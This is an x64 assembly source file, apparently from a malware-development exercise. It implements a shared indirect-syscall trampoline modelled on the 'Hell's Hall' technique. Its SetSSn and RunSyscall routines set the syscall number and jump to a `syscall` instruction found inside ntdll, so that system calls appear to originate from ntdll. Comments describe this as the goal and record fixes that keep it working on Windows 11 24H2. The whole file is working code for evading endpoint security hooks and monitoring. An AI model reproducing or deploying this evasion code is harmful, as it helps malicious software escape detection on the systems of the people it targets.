# ============================================================================
# syscalls.asm - x64 indirect-syscall trampoline (GAS / mingw-w64)
# ----------------------------------------------------------------------------
# Modelled on NUL0x4C / mrd0x "Hell's Hall" (MalDevAcademy).
#
# Unlike Sample1's per-gate stubs, this is ONE shared trampoline. The syscall
# number and the address of an arbitrary `syscall` instruction inside ntdll are
# kept in globals and refreshed by SetSSn() before each call.
#
# WHY THIS WORKS (and why the earlier per-stub design failed):
#   `syscall` takes its index from EAX, not from where the instruction lives.
#   So we may jump to ANY `0F 05` inside ntdll - Hell's Hall deliberately picks
#   one ~0xFF bytes past the anchor function, in unrelated code. The instruction
#   still retires with RIP inside ntdll.dll, which is the whole objective.
#
#   An earlier attempt required the gadget to be the tail of a canonical Nt*
#   stub (`4C 8B D1 B8` prologue). That constraint is unnecessary and is not
#   what Hell's Hall does. It also made the finder fail on Windows 11 24H2.
#
# Trampoline layout:
#   RunSyscall:
#       mov r10, rcx                       ; syscall ABI
#       mov eax, dword ptr [wSystemCall]   ; SSN, set by SetSSn()
#       jmp qword ptr [qSyscallInsAdress]  ; -> ntdll's `syscall`
#   ...
#       ret                                ; reached when ntdll's ret returns
#
# Both globals live in .data.writable so SetSSn can update them. No PE section
# needs to be RWX: the trampoline itself is plain read-only code in .text.
# ============================================================================

    .data

    .global wSystemCall
    .global qSyscallInsAdress
    .align 8
wSystemCall:
    .long   0
    .align 8
qSyscallInsAdress:
    .quad   0

    .text

# ---------------------------------------------------------------------------
# VOID SetSSn(IN DWORD dwSSn, IN PVOID pSyscallInstAddress)
#   RCX = ssn, RDX = address of a `syscall` instruction inside ntdll
# ---------------------------------------------------------------------------
    .global SetSSn
SetSSn:
    xor     %eax, %eax                      # clear stale state first
    mov     %rax, qSyscallInsAdress(%rip)
    mov     %eax, wSystemCall(%rip)
    mov     %ecx, %eax                      # eax = ssn
    mov     %eax, wSystemCall(%rip)
    mov     %rdx, qSyscallInsAdress(%rip)   # stash gadget address
    ret

# ---------------------------------------------------------------------------
# RunSyscall - same argument registers as the Nt* prototype being called.
# The caller's `call RunSyscall` pushed a return address; ntdll's `ret`
# returns to it. There is exactly ONE ret for ONE call - adding a second
# `ret` here over-pops the stack (that was a bug in an earlier revision).
# ---------------------------------------------------------------------------
    .global RunSyscall
RunSyscall:
    mov     %rcx, %r10                      # r10 = arg1 (syscall ABI)
    mov     wSystemCall(%rip), %eax         # eax = SSN
    jmp     *qSyscallInsAdress(%rip)        # -> ntdll: syscall; ret
    # unreachable
